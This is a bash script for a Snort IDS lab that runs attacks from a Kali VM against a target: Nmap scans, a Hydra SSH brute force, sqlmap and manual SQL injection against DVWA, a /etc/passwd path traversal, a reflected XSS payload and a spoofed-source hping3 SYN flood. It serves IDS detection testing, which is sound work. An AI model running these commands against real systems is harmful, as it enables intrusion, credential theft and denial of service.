#!/usr/bin/env bash
###############################################################################
# simulate_attacks.sh – Attack simulation script for the SNORT IDS lab
#
# Run this script from the ATTACKER (Kali Linux) VM.
#
# Usage:
#   bash simulate_attacks.sh <TARGET_IP> [<IDS_SSH_USER>@<IDS_IP>]
#
# The optional second argument is used to open a live alert tail on the IDS
# via SSH after each test (requires key-based SSH access to the IDS).
#
# Tools required on Kali:
#   nmap, hydra, sqlmap, curl, hping3
#   Install with: sudo apt-get install nmap hydra sqlmap curl hping3
###############################################################################
set -euo pipefail

TARGET="${1:?Usage: $0 <TARGET_IP> [IDS_SSH]}"
IDS_SSH="${2:-}"

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; CYAN='\033[0;36m'; NC='\033[0m'
info()    { echo -e "${GREEN}[*]${NC} $*"; }
warn()    { echo -e "${YELLOW}[!]${NC} $*"; }
section() { echo -e "\n${CYAN}════════════════════════════════════════${NC}"; echo -e "${CYAN} $* ${NC}"; echo -e "${CYAN}════════════════════════════════════════${NC}"; }
pause()   { echo -e "${YELLOW}[PAUSE]${NC} Press ENTER to continue to next test..."; read -r; }

check_tool() { command -v "$1" &>/dev/null || { echo -e "${RED}[!] '$1' not found. Install with: sudo apt-get install $1${NC}"; exit 1; }; }

# ── Preflight tool checks ────────────────────────────────────────────────────
for tool in nmap hydra sqlmap curl hping3; do check_tool "$tool"; done

# ────────────────────────────────────────────────────────────────────────────
section "TEST 1 – ICMP Ping Sweep"
# ────────────────────────────────────────────────────────────────────────────
info "Sending 20 ICMP echo requests to $TARGET..."
ping -c 20 -i 0.2 "$TARGET"
pause

# ────────────────────────────────────────────────────────────────────────────
section "TEST 2 – Nmap SYN Scan (-sS)"
# ────────────────────────────────────────────────────────────────────────────
info "Running Nmap SYN stealth scan on $TARGET..."
nmap -sS -p 1-1024 -T4 "$TARGET" -oN /tmp/nmap_syn.txt
cat /tmp/nmap_syn.txt
pause

# ────────────────────────────────────────────────────────────────────────────
section "TEST 3 – Nmap NULL / FIN / XMAS Scans"
# ────────────────────────────────────────────────────────────────────────────
info "Running Nmap NULL scan..."
nmap -sN -p 22,80,443 "$TARGET"
info "Running Nmap FIN scan..."
nmap -sF -p 22,80,443 "$TARGET"
info "Running Nmap XMAS scan..."
nmap -sX -p 22,80,443 "$TARGET"
pause

# ────────────────────────────────────────────────────────────────────────────
section "TEST 4 – Nmap OS & Version Detection"
# ────────────────────────────────────────────────────────────────────────────
info "Running Nmap OS fingerprint + version detection..."
nmap -A -T4 "$TARGET" -oN /tmp/nmap_os.txt
cat /tmp/nmap_os.txt
pause

# ────────────────────────────────────────────────────────────────────────────
section "TEST 5 – SSH Brute-Force (Hydra)"
# ────────────────────────────────────────────────────────────────────────────
info "Running Hydra SSH brute-force against $TARGET (small wordlist)..."
# Create a tiny wordlist for demo purposes.
echo -e "root\nadmin\nuser\ntest\npassword\n123456\ntoor\nkali" > /tmp/users.txt
echo -e "password\n123456\nadmin\nroot\nletmein\nqwerty\ntoor" > /tmp/passwords.txt
hydra -L /tmp/users.txt -P /tmp/passwords.txt -t 4 -V -f ssh://"$TARGET" || true
pause

# ────────────────────────────────────────────────────────────────────────────
section "TEST 6 – SQL Injection (sqlmap on DVWA)"
# ────────────────────────────────────────────────────────────────────────────
DVWA_URL="http://${TARGET}/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit"
info "Running sqlmap against DVWA at $DVWA_URL..."
info "NOTE: First authenticate to DVWA and capture the PHPSESSID cookie."
info "      Replace 'PHPSESSID=YOUR_VALUE' below with your real session cookie."
sqlmap -u "$DVWA_URL" \
    --cookie="PHPSESSID=REPLACE_ME;security=low" \
    --level=3 --risk=2 \
    --dbs --batch \
    --output-dir=/tmp/sqlmap_output || true
info "sqlmap output saved to /tmp/sqlmap_output"
pause

# ────────────────────────────────────────────────────────────────────────────
section "TEST 7 – Manual SQL Injection with curl"
# ────────────────────────────────────────────────────────────────────────────
info "Sending SQLi payloads via curl..."

# Classic OR 1=1
curl -s "http://${TARGET}/dvwa/vulnerabilities/sqli/?id=1'+OR+'1'='1&Submit=Submit" \
    -H "Cookie: PHPSESSID=REPLACE_ME; security=low" | grep -i "First name" || true

# UNION SELECT
curl -s "http://${TARGET}/dvwa/vulnerabilities/sqli/?id=1'+UNION+SELECT+user,password+FROM+users--&Submit=Submit" \
    -H "Cookie: PHPSESSID=REPLACE_ME; security=low" | grep -i "First name" || true
pause

# ────────────────────────────────────────────────────────────────────────────
section "TEST 8 – Directory Traversal (LFI)"
# ────────────────────────────────────────────────────────────────────────────
info "Testing directory traversal / LFI..."
curl -v "http://${TARGET}/dvwa/vulnerabilities/fi/?page=../../../../etc/passwd" \
    -H "Cookie: PHPSESSID=REPLACE_ME; security=low" || true
pause

# ────────────────────────────────────────────────────────────────────────────
section "TEST 9 – XSS (Reflected)"
# ────────────────────────────────────────────────────────────────────────────
info "Testing reflected XSS..."
curl -s "http://${TARGET}/dvwa/vulnerabilities/xss_r/?name=<script>alert('XSS')</script>" \
    -H "Cookie: PHPSESSID=REPLACE_ME; security=low" | grep -i "script" || true
pause

# ────────────────────────────────────────────────────────────────────────────
section "TEST 10 – Nikto Web Scanner"
# ────────────────────────────────────────────────────────────────────────────
info "Running Nikto web vulnerability scan against $TARGET..."
nikto -h "http://${TARGET}" -output /tmp/nikto_output.txt || true
cat /tmp/nikto_output.txt
pause

# ────────────────────────────────────────────────────────────────────────────
section "TEST 11 – SYN Flood (DoS) with hping3"
# ────────────────────────────────────────────────────────────────────────────
info "Sending SYN flood to $TARGET:80 for 5 seconds (hping3)..."
warn "This is a DoS test – duration limited to 5 seconds."
timeout 5 hping3 --syn --flood --rand-source -p 80 "$TARGET" || true
pause

# ────────────────────────────────────────────────────────────────────────────
section "ALL TESTS COMPLETE"
# ────────────────────────────────────────────────────────────────────────────
info "All attack simulations finished."
if [[ -n "$IDS_SSH" ]]; then
    info "Fetching last 50 SNORT alerts from IDS ($IDS_SSH)..."
    ssh "$IDS_SSH" "sudo tail -n 50 /var/log/snort/alert" || true
fi
info "Review the SNORT alert log at /var/log/snort/alert on the IDS VM."
